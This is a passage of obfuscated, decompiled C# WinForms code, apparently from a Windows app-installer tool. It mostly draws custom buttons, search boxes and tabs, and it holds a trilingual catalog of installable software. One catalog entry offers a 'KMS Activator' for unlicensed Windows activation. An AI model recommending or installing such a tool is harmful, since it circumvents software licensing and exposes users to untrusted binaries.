			flag |= _0005_0016._0008(ref this.m__0005, this.m__0003 ? 1f : 0f, 12f, _0008);
			if (this.m__000F < 1f)
			{
				this.m__000F = Math.Min(1f, this.m__000F + _0008 * 5.2f);
				flag |= this.m__000F < 1f;
			}
			int num2 = 260;
			if (base._0006() != num2)
			{
				_0006(num2);
				flag = true;
			}
			if (flag)
			{
				Invalidate();
			}
			return flag;
		}

		private void _0008(bool _0008)
		{
			if (this.m__0003 != _0008)
			{
				this.m__0003 = _0008;
				this.m__000E_2001?.Invoke(this, EventArgs.Empty);
			}
		}

		protected override void OnMouseEnter(EventArgs _0008)
		{
			this._0008(_0008: true);
			base.OnMouseEnter(_0008);
		}

		protected override void OnMouseLeave(EventArgs _0008)
		{
			this._0008(_0008: false);
			base.OnMouseLeave(_0008);
		}

		private new void _0006()
		{
			if (this.m__0008 == null || !this.m__0008.IsHandleCreated)
			{
				return;
			}
			try
			{
				_0008(this.m__0008.Handle, 5377, new IntPtr(1), this.m__0006 ?? string.Empty);
			}
			catch
			{
			}
		}

		protected override void OnResize(EventArgs _0008)
		{
			base.OnResize(_0008);
			if (this.m__0008 != null && this.m__000E != null)
			{
				int num = Math.Max(20, base._0006() - 48);
				this.m__0008._0006(num);
				this.m__000E._0008(new Size(num, 22));
			}
		}

		protected override void _0002_2005_2002_2008_2006_2000_000E(PaintEventArgs _0008)
		{
			_0008.Graphics.Clear(_0005_0016.m__0008);
		}

		protected override void _0002_2005_2002_2008_2006_2000_0008(PaintEventArgs _0008)
		{
			Graphics graphics = _0008.Graphics;
			graphics.SmoothingMode = SmoothingMode.AntiAlias;
			float num = _0005_0016._0008(this.m__000F);
			RectangleF rectangleF = new RectangleF(0.5f, 0.5f, base._0006() - 1, _0003() - 1);
			Color color = _0005_0016._0008(Color.FromArgb(38, 38, 38), Color.FromArgb(82, 82, 82), Math.Max(this.m__0002, this.m__0005 * 0.45f));
			color = _0005_0016._0008(color, (int)Math.Round(255f * num));
			using (GraphicsPath path = _0005_0016._0006_2004._0008(rectangleF, 4))
			{
				SolidBrush solidBrush = new SolidBrush(_0005_0016._0008(_0005_0016._0006_2004.m__0006_2001, (int)Math.Round(255f * num)));
				try
				{
					graphics.FillPath(solidBrush, path);
				}
				finally
				{
					((IDisposable)solidBrush).Dispose();
				}
				Pen pen = new Pen(color, 1f);
				try
				{
					graphics.DrawPath(pen, path);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
			Color color2 = _0005_0016._0008(_0005_0016._0008(Color.FromArgb(106, 106, 106), _0005_0016.m__0008_2001, Math.Max(this.m__0002, this.m__0005 * 0.55f)), (int)Math.Round(255f * num));
			float num2 = (float)_0003() / 2f;
			using Pen pen2 = new Pen(color2, 1.5f)
			{
				StartCap = LineCap.Round,
				EndCap = LineCap.Round
			};
			graphics.DrawEllipse(pen2, 12f, num2 - 6.5f, 10f, 10f);
			graphics.DrawLine(pen2, 20.5f, num2 + 2f, 24f, num2 + 5.5f);
		}

		private static GraphicsPath _0008(RectangleF _0008, int _000E)
		{
			int num = Math.Max(2, _000E * 2);
			GraphicsPath graphicsPath = new GraphicsPath();
			graphicsPath.AddArc(_0008.X, _0008.Y, num, num, 180f, 90f);
			graphicsPath.AddArc(_0008.Right - (float)num, _0008.Y, num, num, 270f, 90f);
			graphicsPath.AddArc(_0008.Right - (float)num, _0008.Bottom - (float)num, num, num, 0f, 90f);
			graphicsPath.AddArc(_0008.X, _0008.Bottom - (float)num, num, num, 90f, 90f);
			graphicsPath.CloseFigure();
			return graphicsPath;
		}

		private void _0008(object _0008, EventArgs _000E)
		{
			this.m__0008_2001?.Invoke(this, EventArgs.Empty);
			this.m__000E_2001?.Invoke(this, EventArgs.Empty);
		}

		private void _000E(object _0008, EventArgs _000E)
		{
			_0006();
		}

		private void _0006(object _0008, EventArgs _000E)
		{
			this.m__000E_2001?.Invoke(this, EventArgs.Empty);
		}

		private void _0003(object _0008, EventArgs _000E)
		{
			this.m__000E_2001?.Invoke(this, EventArgs.Empty);
		}

		private void _0002(object _0008, EventArgs _000E)
		{
			this._0008(_0008: true);
		}

		private void _0005(object _0008, EventArgs _000E)
		{
			this._0008(_0008: false);
		}

		private void _000F(object _0008, EventArgs _000E)
		{
			this.m__0008.Focus();
		}

		private void _0008_2001(object _0008, EventArgs _000E)
		{
			this._0008(_0008: true);
		}

		private void _000E_2001(object _0008, EventArgs _000E)
		{
			this._0008(_0008: false);
		}

		private void _0006_2001(object _0008, EventArgs _000E)
		{
			this.m__0008.Focus();
		}
	}

	[Serializable]
	private new sealed class _0008
	{
		public static readonly _0008 _0008 = new _0008();

		public static Func<(string, (string, string)[]), string> _000E;

		public static Func<(string, (string, string)[]), string> _0006;

		internal string _0008((string, (string, string)[]) _0008)
		{
			return _0005_0016._0008(_0008.Item1);
		}

		internal string _000E((string, (string, string)[]) _0008)
		{
			return _0005_0016._0008(_0008.Item1);
		}
	}

	internal enum _0008_0003
	{

	}

	private sealed class _0008_2001
	{
		public _0005_2001 _0008;

		public _000F _000E;

		internal void _0008(object _0008, EventArgs _000E)
		{
			this._000E._000E._000E._0008(this._0008._0008());
		}
	}

	private sealed class _0008_2004 : _0006_200A_2007
	{
		private new bool m__0008 = true;

		private new bool m__000E;

		private new float m__0006 = 11.5f;

		private new bool _0003;

		private new bool _0002;

		private new EventHandler _0005;

		public _0008_2004()
		{
			SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.SupportsTransparentBackColor | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
			DoubleBuffered = true;
			BackColor = _0005_0016.m__0008;
			Cursor = Cursors.Hand;
			_0003(26);
			_0006(60);
		}

		public new bool _0008()
		{
			return this.m__0008;
		}

		public void _0008(bool _0008)
		{
			this.m__0008 = _0008;
		}

		public new bool _000E()
		{
			return this.m__000E;
		}

		public void _000E(bool _0008)
		{
			this.m__000E = _0008;
		}

		public new float _0008()
		{
			return this.m__0006;
		}

		public void _0008(float _0008)
		{
			this.m__0006 = _0008;
		}

		public new bool _0006()
		{
			return _0003;
		}

		public void _0006(bool _0008)
		{
			if (_0003 != _0008)
			{
				_0003 = _0008;
				Invalidate();
			}
		}

		public void _0008(EventHandler _0008)
		{
			EventHandler eventHandler = _0005;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Combine(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _0005, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _000E(EventHandler _0008)
		{
			EventHandler eventHandler = _0005;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Remove(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _0005, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		protected override void OnTextChanged(EventArgs _0008)
		{
			base.OnTextChanged(_0008);
			this._0008();
			Invalidate();
		}

		protected override void OnMouseEnter(EventArgs _0008)
		{
			_0002 = true;
			Invalidate();
			base.OnMouseEnter(_0008);
		}

		protected override void OnMouseLeave(EventArgs _0008)
		{
			_0002 = false;
			Invalidate();
			base.OnMouseLeave(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_0006(MouseEventArgs _0008)
		{
			if (_0008.Button == MouseButtons.Left && base._000E().Contains(_0008.Location))
			{
				_0005?.Invoke(this, EventArgs.Empty);
			}
			base._0006_200A_2007_2008_2006_2000_0006(_0008);
		}

		private new void _0008()
		{
			if (!this._0008())
			{
				return;
			}
			try
			{
				using Graphics graphics = base._0008();
				Font font = _0006_2006_200B._0008(this._0008(), (_000F_0010)500);
				_0006((int)Math.Ceiling(graphics.MeasureString(Text ?? string.Empty, font).Width) + 22);
			}
			catch
			{
			}
		}

		protected override void _0006_200A_2007_2008_2006_2000_000E(PaintEventArgs _0008)
		{
		}

		protected override void _0006_200A_2007_2008_2006_2000_0008(PaintEventArgs _0008)
		{
			if (base._0006() <= 2 || _0003() <= 2)
			{
				return;
			}
			Graphics graphics = _0008.Graphics;
			graphics.SmoothingMode = SmoothingMode.AntiAlias;
			graphics.TextRenderingHint = TextRenderingHint.ClearTypeGridFit;
			Color color;
			Color color2;
			Color color3;
			if (_000E())
			{
				color = (_0002 ? Color.FromArgb(230, 230, 230) : Color.FromArgb(240, 240, 240));
				color2 = Color.FromArgb(10, 10, 10);
				color3 = color;
			}
			else if (_0003)
			{
				color = Color.FromArgb(240, 240, 240);
				color2 = Color.FromArgb(10, 10, 10);
				color3 = color;
			}
			else
			{
				color = (_0002 ? Color.FromArgb(20, 20, 20) : _0005_0016.m__0008);
				color2 = (_0002 ? _0005_0016.m__0008_2001 : _0005_0016.m__000E_2001);
				color3 = (_0002 ? Color.FromArgb(60, 60, 60) : _0005_0016.m__0005);
			}
			int num = (this._0008() ? (_0003() / 2) : 8);
			RectangleF rectangleF = new RectangleF(0.5f, 0.5f, base._0006() - 1, _0003() - 1);
			using (GraphicsPath path = _0005_0016._0008_2004._0008(rectangleF, num))
			{
				SolidBrush solidBrush = new SolidBrush(color);
				try
				{
					graphics.FillPath(solidBrush, path);
				}
				finally
				{
					((IDisposable)solidBrush).Dispose();
				}
			}
			using (GraphicsPath path2 = _0005_0016._0008_2004._0008(rectangleF, num))
			{
				Pen pen = new Pen(color3, 1f);
				try
				{
					graphics.DrawPath(pen, path2);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
			try
			{
				_000F_0010 obj = (_000E() ? ((_000F_0010)600) : ((_000F_0010)500));
				Font font = _0006_2006_200B._0008(this._0008(), obj);
				StringFormat format = new StringFormat
				{
					Alignment = StringAlignment.Center,
					LineAlignment = StringAlignment.Center,
					Trimming = StringTrimming.EllipsisCharacter,
					FormatFlags = StringFormatFlags.NoWrap
				};
				SolidBrush solidBrush2 = new SolidBrush(color2);
				try
				{
					graphics.DrawString(Text ?? string.Empty, font, solidBrush2, new RectangleF(0f, 0f, base._0006(), _0003()), format);
				}
				finally
				{
					((IDisposable)solidBrush2).Dispose();
				}
			}
			catch
			{
			}
		}

		private static GraphicsPath _0008(RectangleF _0008, int _000E)
		{
			int num = Math.Max(2, _000E * 2);
			GraphicsPath graphicsPath = new GraphicsPath();
			graphicsPath.AddArc(_0008.X, _0008.Y, num, num, 180f, 90f);
			graphicsPath.AddArc(_0008.Right - (float)num, _0008.Y, num, num, 270f, 90f);
			graphicsPath.AddArc(_0008.Right - (float)num, _0008.Bottom - (float)num, num, num, 0f, 90f);
			graphicsPath.AddArc(_0008.X, _0008.Bottom - (float)num, num, num, 90f, 90f);
			graphicsPath.CloseFigure();
			return graphicsPath;
		}
	}

	private new sealed class _000E
	{
		public int _0008;

		public _0005_0016 _000E;

		internal void _0008(object _0008, EventArgs _000E)
		{
			this._000E._0006(this._0008);
		}
	}

	private sealed class _000E_2001
	{
		public _0005_0016 _0008;

		public string _000E;

		public _0008_0003 _0006;

		public float _0003;

		public string _0002;

		internal void _0008()
		{
			this._0008._0008(_000E, _0006, _0003, _0002);
		}
	}

	internal sealed class _000E_2004
	{
		public _0008_0003 _0008;

		public float _000E;

		public string _0006 = string.Empty;
	}

	private sealed class _000F
	{
		public (string, (string, string)[]) _0008;

		public _0005 _000E;

		internal bool _0008((string, string) _0008)
		{
			return _0005_0016._0008(this._0008.Item1, _0008, _000E._0008);
		}
	}

	private sealed class _000F_2001 : _0006_200A_2007
	{
		private new bool m__0008;

		private new bool m__000E;

		private new float m__0006;

		private new float m__0003;

		private new float _0002 = 1f;

		private new float _0005;

		private bool _000F;

		private EventHandler _0008_2001;

		private EventHandler _000E_2001;

		private int _0006_2001 = -1;

		public _000F_2001()
		{
			SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.Selectable | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
			DoubleBuffered = true;
			BackColor = _0005_0016.m__0008;
			Cursor = Cursors.Hand;
			_0003(36);
			_0006(48);
			base.TabStop = true;
			base.AccessibleRole = AccessibleRole.PageTab;
		}

		public new bool _0008()
		{
			return this.m__0008;
		}

		public void _0008(bool _0008)
		{
			if (this.m__0008 != _0008)
			{
				this.m__0008 = _0008;
				_000E_2001?.Invoke(this, EventArgs.Empty);
			}
		}

		public void _0008(EventHandler _0008)
		{
			EventHandler eventHandler = _0008_2001;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Combine(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _0008_2001, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _000E(EventHandler _0008)
		{
			EventHandler eventHandler = _0008_2001;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Remove(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _0008_2001, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _0006(EventHandler _0008)
		{
			EventHandler eventHandler = _000E_2001;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Combine(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _000E_2001, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _0003(EventHandler _0008)
		{
			EventHandler eventHandler = _000E_2001;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Remove(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _000E_2001, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public new int _0008()
		{
			return _0006_2001;
		}

		public new void _0008(int _0008)
		{
			if (_0006_2001 != _0008)
			{
				_0006_2001 = _0008;
				this._0008();
				Invalidate();
			}
		}

		private new string _0008()
		{
			if (_0006_2001 >= 0)
			{
				return _0006_2001.ToString();
			}
			return string.Empty;
		}

		private new void _0008()
		{
			try
			{
				Bitmap bitmap = new Bitmap(1, 1);
				try
				{
					using Graphics graphics = Graphics.FromImage(bitmap);
					float num = _0005_2007_200B._0008(graphics, Text ?? string.Empty, _0006_2006_200B._0008(13f, (_000F_0010)500));
					if (_0008().Length > 0)
					{
						num += 6f + _0005_2007_200B._0008(graphics, _0008(), _0006_2006_200B._000E(11f, (_000F_0010)400));
					}
					_0006(Math.Max(24, (int)Math.Ceiling(num) + 2));
				}
				finally
				{
					((IDisposable)bitmap).Dispose();
				}
			}
			catch
			{
			}
		}

		public void _0008(float _0008)
		{
			_0002 = 0f;
			_0005 = Math.Max(0f, _0008);
			_000F = true;
			this.m__0006 = (this.m__0008 ? 0f : this.m__0006);
			Invalidate();
		}

		public new void _000E()
		{
			_0002 = 1f;
			_0005 = 0f;
			_000F = false;
			this.m__0006 = (this.m__0008 ? 1f : 0f);
			Invalidate();
		}

		public bool _0008(float _0008)
		{
			bool flag = false;
			flag |= _0005_0016._0008(ref this.m__0006, this.m__0008 ? 1f : 0f, 18f, _0008);
			flag |= _0005_0016._0008(ref this.m__0003, (this.m__000E || Focused) ? 1f : 0f, 15f, _0008);
			if (_000F)
			{
				if (_0005 > 0f)
				{
					_0005 -= _0008;
					flag = true;
				}
				else
				{
					_0002 = Math.Min(1f, _0002 + _0008 * 7f);
					_000F = _0002 < 1f;
					flag |= _000F;
				}
			}
			if (flag)
			{
				Invalidate();
			}
			return flag;
		}

		protected override void OnTextChanged(EventArgs _0008)
		{
			base.OnTextChanged(_0008);
			this._0008();
			base.AccessibleName = Text;
			Invalidate();
		}

		protected override void OnMouseEnter(EventArgs _0008)
		{
			this.m__000E = true;
			_000E_2001?.Invoke(this, EventArgs.Empty);
			base.OnMouseEnter(_0008);
		}

		protected override void OnMouseLeave(EventArgs _0008)
		{
			this.m__000E = false;
			_000E_2001?.Invoke(this, EventArgs.Empty);
			base.OnMouseLeave(_0008);
		}

		protected override void OnGotFocus(EventArgs _0008)
		{
			_000E_2001?.Invoke(this, EventArgs.Empty);
			base.OnGotFocus(_0008);
		}

		protected override void OnLostFocus(EventArgs _0008)
		{
			_000E_2001?.Invoke(this, EventArgs.Empty);
			base.OnLostFocus(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_0006(MouseEventArgs _0008)
		{
			if (_0008.Button == MouseButtons.Left && base._000E().Contains(_0008.Location))
			{
				Focus();
				_0008_2001?.Invoke(this, EventArgs.Empty);
			}
			base._0006_200A_2007_2008_2006_2000_0006(_0008);
		}

		protected override void OnKeyDown(KeyEventArgs _0008)
		{
			if (_0008.KeyCode == Keys.Return || _0008.KeyCode == Keys.Space)
			{
				_0008_2001?.Invoke(this, EventArgs.Empty);
				_0008.Handled = true;
			}
			base.OnKeyDown(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_000E(PaintEventArgs _0008)
		{
			_0008.Graphics.Clear(BackColor);
		}

		protected override void _0006_200A_2007_2008_2006_2000_0008(PaintEventArgs _0008)
		{
			Graphics graphics = _0008.Graphics;
			_0005_2007_200B._0008(graphics);
			float num = _0005_0016._0008(_0002);
			Color color = _0005_0016._0008(_0005_0016._0008(Color.FromArgb(140, 140, 140), _0005_0016.m__0008_2001, Math.Max(this.m__0006, this.m__0003 * 0.72f)), (int)Math.Round(255f * num));
			Font font = _0006_2006_200B._0008(13f, (_000F_0010)500);
			Font font2 = _0006_2006_200B._000E(11f, (_000F_0010)400);
			float num2 = _0005_2007_200B._0008(graphics, font);
			float num3 = ((float)(_0003() - 2) - num2) / 2f + (1f - num) * 4f;
			SolidBrush solidBrush = new SolidBrush(color);
			try
			{
				_0005_2007_200B._0008(graphics, Text ?? string.Empty, font, solidBrush, 0f, num3);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
			if (this._0008().Length > 0)
			{
				float num4 = _0005_2007_200B._0008(graphics, Text ?? string.Empty, font) + 6f;
				SolidBrush solidBrush2 = new SolidBrush(_0005_0016._0008(Color.FromArgb(106, 106, 106), (int)Math.Round(255f * num)));
				try
				{
					_0005_2007_200B._0008(graphics, this._0008(), font2, solidBrush2, num4, num3 + (num2 - _0005_2007_200B._0008(graphics, font2)) - 1f);
				}
				finally
				{
					((IDisposable)solidBrush2).Dispose();
				}
			}
			float num5 = _0005_0016._0008(this.m__0006) * num;
			if (num5 > 0.001f)
			{
				float num6 = (float)_0006() * num5;
				SolidBrush solidBrush3 = new SolidBrush(_0005_0016._0008(_0005_0016.m__0008_2001, (int)Math.Round(255f * num5)));
				try
				{
					graphics.FillRectangle(solidBrush3, 0f, _0003() - 2, num6, 2f);
				}
				finally
				{
					((IDisposable)solidBrush3).Dispose();
				}
			}
		}
	}

	private new static readonly Color m__0008 = Color.FromArgb(10, 10, 10);

	private new static readonly Color m__000E = Color.FromArgb(14, 14, 14);

	private new static readonly Color m__0006 = Color.FromArgb(20, 20, 20);

	private new static readonly Color m__0003 = Color.FromArgb(23, 23, 23);

	private new static readonly Color m__0002 = Color.FromArgb(28, 28, 28);

	private new static readonly Color m__0005 = Color.FromArgb(36, 36, 36);

	private static readonly Color m__000F = Color.FromArgb(28, 28, 28);

	private static readonly Color m__0008_2001 = Color.FromArgb(240, 240, 240);

	private static readonly Color m__000E_2001 = Color.FromArgb(138, 138, 138);

	private static readonly Color m__0006_2001 = Color.FromArgb(90, 90, 90);

	private readonly List<(string, (string, string)[])> m__0003_2001 = new List<(string, (string, string)[])>();

	private _0006_2005_2002 m__0002_2001;

	private _0006_2005_2002 m__0005_2001;

	private _0006_2005_2002 m__000F_2001;

	private _0006_2005_2002 m__0008_2004;

	private _0006_2005_2002 m__000E_2004;

	private _0006_2005_2002 m__0006_2004;

	private _0006_2004 m__0003_2004;

	private readonly List<_000F_2001> m__0002_2004 = new List<_000F_2001>();

	private readonly List<_0005_2001> m__0005_2004 = new List<_0005_2001>();

	private readonly HashSet<_0005_2001> m__000F_2004 = new HashSet<_0005_2001>();

	private string m__0008_2006 = string.Empty;

	private bool m__000E_2006;

	private int m__0006_2006;

	private Action<float> m__0003_2006;

	private bool m__0002_2006;

	private float m__0005_2006 = 1f;

	private int _000F_2006;

	private _0005_2004 _0008_200A;

	private _0003_2008_2007 _000E_200A;

	private float _0006_200A;

	private float _0003_200A;

	private string[] _0002_200A;

	private int _0005_200A;

	private List<_0008_2004> _000F_200A = new List<_0008_2004>();

	private readonly List<_0002_2004> _0008_2008 = new List<_0002_2004>();

	private int _000E_2008 = -1;

	private PictureBox _0006_2008;

	private _000E_2005_2002 _0003_2008;

	private _000E_2005_2002 _0002_2008;

	private _000E_2005_2002 _0005_2008;

	private _0006_2005_2002 _000F_2008;

	private _0006_2005_2002 _0008_2003;

	private _0006_2005_2002 _000E_2003;

	private _0006_2005_2002 _0006_2003;

	private _0008_2004 _0003_2003;

	internal bool _0002_2003;

	private _0006_2004_2004 _0005_2003;

	private readonly Dictionary<string, _000E_2004> _000F_2003 = new Dictionary<string, _000E_2004>();

	private IContainer _0008_2002;

	private _0006_2005_2002 _000E_2002;

	private _0006_2005_2002 _0006_2002;

	private _000F_200B_2002 _0003_2002;

	public _0005_0016()
	{
		_0002_2006();
		typeof(_0006_2005_2002).InvokeMember("DoubleBuffered", BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.SetProperty, null, _0006_2002, new object[1] { true });
		_000E();
		_0006();
	}

	internal new void _0008()
	{
		_0002_2003 = false;
		_0006_2004();
		_0003_2006();
	}

	private new void _000E()
	{
		this.m__0003_2001.Add((_0006_2007_2002._0008("System & Utilities", "Sistema e Utilitários", "Sistema y Utilidades"), new(string, string)[10]
		{
			("7-Zip", _0006_2007_2002._0008("File compression", "Compactador de arquivos", "Compresor de archivos")),
			("Autorun", _0006_2007_2002._0008("Manage startup programs", "Gerenciar inicialização", "Gestionar inicio")),
			("Everything", _0006_2007_2002._0008("Fast file search engine", "Buscador rápido de arquivos", "Buscador rápido de archivos")),
			("Geek", _0006_2007_2002._0008("Uninstall Apps", "Desinstalar apps", "Desinstalar apps")),
			("Notepad++", _0006_2007_2002._0008("Advanced text editor", "Editor de texto avançado", "Editor de texto avanzado")),
			("Open Shell", _0006_2007_2002._0008("Classic Start Menu", "Menu Iniciar clássico", "Menú Inicio clásico")),
			("Process Explorer", _0006_2007_2002._0008("Advanced task manager", "Gerenciador de tarefas", "Administrador de tareas")),
			("Revo Uninstaller", _0006_2007_2002._0008("Uninstall Apps", "Desinstalar apps", "Desinstalar apps")),
			("StartAllBack", _0006_2007_2002._0008("Classic Start Menu", "Menu Iniciar clássico", "Menú Inicio clásico")),
			("Unlocker", _0006_2007_2002._0008("Delete locked files", "Deletar arquivos bloqueados", "Eliminar archivos bloqueados"))
		}));
		this.m__0003_2001.Add((_0006_2007_2002._0008("Drivers & Runtimes", "Drivers e Runtimes", "Drivers y Runtimes"), new(string, string)[10]
		{
			("AMD Chipset", _0006_2007_2002._0008("AMD chipset drivers", "Drivers de chipset AMD", "Drivers de chipset AMD")),
			("Bluetooth Driver", "Driver Bluetooth"),
			("DDU", _0006_2007_2002._0008("Display driver uninstaller", "Limpar drivers de vídeo", "Limpiar drivers de video")),
			("DirectX", _0006_2007_2002._0008("Graphics API for gaming", "API gráfica para jogos", "API gráfica para juegos")),
			("Drivers Tools", _0006_2007_2002._0008("Drivers Download", "Download de drivers", "Descarga de drivers")),
			("Internet Driver", _0006_2007_2002._0008("Network adapter drivers", "Drivers de rede", "Drivers de red")),
			("KMS Activator", _0006_2007_2002._0008("Windows activation tool", "Ativador do Windows", "Activador de Windows")),
			("VC++ Redist", _0006_2007_2002._0008("Install Runtimes", "Instalar Runtimes", "Instalar Runtimes")),
			("NVCleanstall", _0006_2007_2002._0008("NVIDIA driver installer", "Instalador de driver NVIDIA", "Instalador de driver NVIDIA")),
			("Radeon Slimmer", _0006_2007_2002._0008("AMD driver debloater", "Limpador de driver AMD", "Limpiador de driver AMD"))
		}));
		this.m__0003_2001.Add((_0006_2007_2002._0008("Gaming Platforms", "Plataformas de Jogos", "Plataformas de Juegos"), new(string, string)[6]
		{
			("EA App", "Launcher EA"),
			("Epic Games", "Launcher Epic Games"),
			("FiveM", _0006_2007_2002._0008("GTA V multiplayer mod", "Mod multiplayer GTA V", "Mod multijugador GTA V")),
			("Rockstar", "Launcher Rockstar"),
			("Steam", _0006_2007_2002._0008("Gaming platform", "Plataforma de jogos", "Plataforma de juegos")),
			("Ubisoft Connect", "Plataforma Ubisoft")
		}));
		this.m__0003_2001.Add((_0006_2007_2002._0008("Games", "Jogos", "Juegos"), new(string, string)[3]
		{
			("League of Legends", _0006_2007_2002._0008("Popular MOBA game", "Jogo MOBA popular", "Juego MOBA popular")),
			("Valorant", "FPS"),
			("Minecraft", _0006_2007_2002._0008("Sandbox game", "Jogo sandbox", "Juego sandbox"))
		}));
		this.m__0003_2001.Add((_0006_2007_2002._0008("Monitoring & Benchmark", "Monitoramento", "Monitoreo"), new(string, string)[12]
		{
			("CapFrameX", _0006_2007_2002._0008("Frame time analysis", "Análise de frames", "Análisis de frames")),
			("CPU-Z", _0006_2007_2002._0008("CPU information", "Informações da CPU", "Información de CPU")),
			("GPU-Z", _0006_2007_2002._0008("Graphics card info", "Info da placa de vídeo", "Info de tarjeta gráfica")),
			("HWiNFO", _0006_2007_2002._0008("Hardware information", "Informações de hardware", "Información de hardware")),
			("HWMonitor", _0006_2007_2002._0008("Hardware monitoring", "Monitoramento de hardware", "Monitoreo de hardware")),
			("LatencyMon", _0006_2007_2002._0008("System latency monitor", "Monitor de latência", "Monitor de latencia")),
			("MSI Afterburner", _0006_2007_2002._0008("GPU overclocking", "Overclock de GPU", "Overclock de GPU")),
			("OCAT", _0006_2007_2002._0008("Performance capture", "Captura de desempenho", "Captura de rendimiento")),
			("OCCT", _0006_2007_2002._0008("System stability tester", "Teste de estabilidade", "Prueba de estabilidad")),
			("Prime95", _0006_2007_2002._0008("CPU stress testing", "Teste de estresse CPU", "Prueba de estrés CPU")),
			("TestMem5", _0006_2007_2002._0008("Memory testing", "Teste de memória", "Prueba de memoria")),
			("ZenTimings", _0006_2007_2002._0008("Ryzen memory timings", "Timings Ryzen", "Timings Ryzen"))
		}));
		this.m__0003_2001.Add((_0006_2007_2002._0008("Browsers & Communication", "Web e Chat", "Web y Chat"), new(string, string)[6]
		{
			("Brave", _0006_2007_2002._0008("Browser", "Navegador", "Navegador")),
			("Google Chrome", _0006_2007_2002._0008("Fast web browsing", "Navegação rápida", "Navegación rápida")),
			("Microsoft Edge", _0006_2007_2002._0008("Microsoft browser", "Navegador Microsoft", "Navegador Microsoft")),
			("Discord", _0006_2007_2002._0008("Voice and chat for gamers", "Voz e chat para gamers", "Voz y chat para gamers")),
			("Medal.tv", _0006_2007_2002._0008("Clip and share gameplay", "Gravar gameplay", "Grabar gameplay")),
			("TeamSpeak", _0006_2007_2002._0008("Voice communication", "Comunicação por voz", "Comunicación por voz"))
		}));
		this.m__0003_2001.Add((_0006_2007_2002._0008("Development & Media", "Desenvolvimento e Mídia", "Desarrollo y Medios"), new(string, string)[6]
		{
			("OBS Studio", _0006_2007_2002._0008("Streaming and recording", "Streaming e gravação", "Streaming y grabación")),
			("qBittorrent", _0006_2007_2002._0008("Torrent download client", "Cliente de torrent", "Cliente de torrent")),
			("Spotify", _0006_2007_2002._0008("Music streaming service", "Streaming de música", "Streaming de música")),
			("VLC Player", _0006_2007_2002._0008("Universal media player", "Player de mídia universal", "Reproductor multimedia")),
			("Visual Studio", _0006_2007_2002._0008("Development IDE", "IDE de desenvolvimento", "IDE de desarrollo")),
			("VS Code", _0006_2007_2002._0008("Lightweight code editor", "Editor de código leve", "Editor de código ligero"))
		}));
		this.m__0003_2001.Add((_0006_2007_2002._0008("Peripherals", "Periféricos", "Periféricos"), new(string, string)[3]
		{
			("Logitech G HUB", _0006_2007_2002._0008("Logitech device manager", "Gerenciador Logitech", "Gestor Logitech")),
			("Faceit", "Anti-cheat"),
			("GamersClub", "Anti-cheat")
		}));
	}

	private static string _0008(string _0008)
	{
		if (_0008.StartsWith("Sistema") || _0008.StartsWith("System"))
		{
			return _0006_2007_2002._0008("System", "Sistema", "Sistema");
		}
		if (_0008.StartsWith("Drivers"))
		{
			return "Drivers";
		}
		if (_0008.StartsWith("Plataformas") || _0008.StartsWith("Gaming Plat"))
		{
			return _0006_2007_2002._0008("Platforms", "Plataformas", "Plataformas");
		}
		if (_0008.StartsWith("Monitor"))
		{
			return _0006_2007_2002._0008("Monitoring", "Monitoramento", "Monitoreo");
		}
		if (_0008.StartsWith("Desenvolv") || _0008.StartsWith("Development"))
		{
			return _0006_2007_2002._0008("Media", "Mídia", "Medios");
		}
		if (_0008.StartsWith("Browsers") || _0008.StartsWith("Web"))
		{
			return _0006_2007_2002._0008("Web", "Web", "Web");
		}
		if (_0008.StartsWith("Jogos") || _0008.StartsWith("Games"))
		{
			return _0006_2007_2002._0008("Games", "Jogos", "Juegos");
		}
		if (_0008.StartsWith("Periféricos") || _0008.StartsWith("Peripherals"))
		{
			return _0006_2007_2002._0008("Peripherals", "Periféricos", "Periféricos");
		}
		return _0008;
	}

	private new void _0006()
	{
		SuspendLayout();
		BackColor = _0005_0016.m__0008;
		_000E_2002.BackColor = _0005_0016.m__0008;
		_000E_2002.Dock = DockStyle.Fill;
		_000E_2002._0008(new Padding(0));
		_0006_2002.BackColor = _0005_0016.m__0008;
		_0006_2002.Dock = DockStyle.Fill;
		_0006_2002._0008(new Padding(0));
		_0006_2002.AutoScroll = false;
		if (_0003_2002 != null)
		{
			_0003_2002.Visible = false;
		}
		for (int num = _0006_2002.Controls.Count - 1; num >= 0; num--)
		{
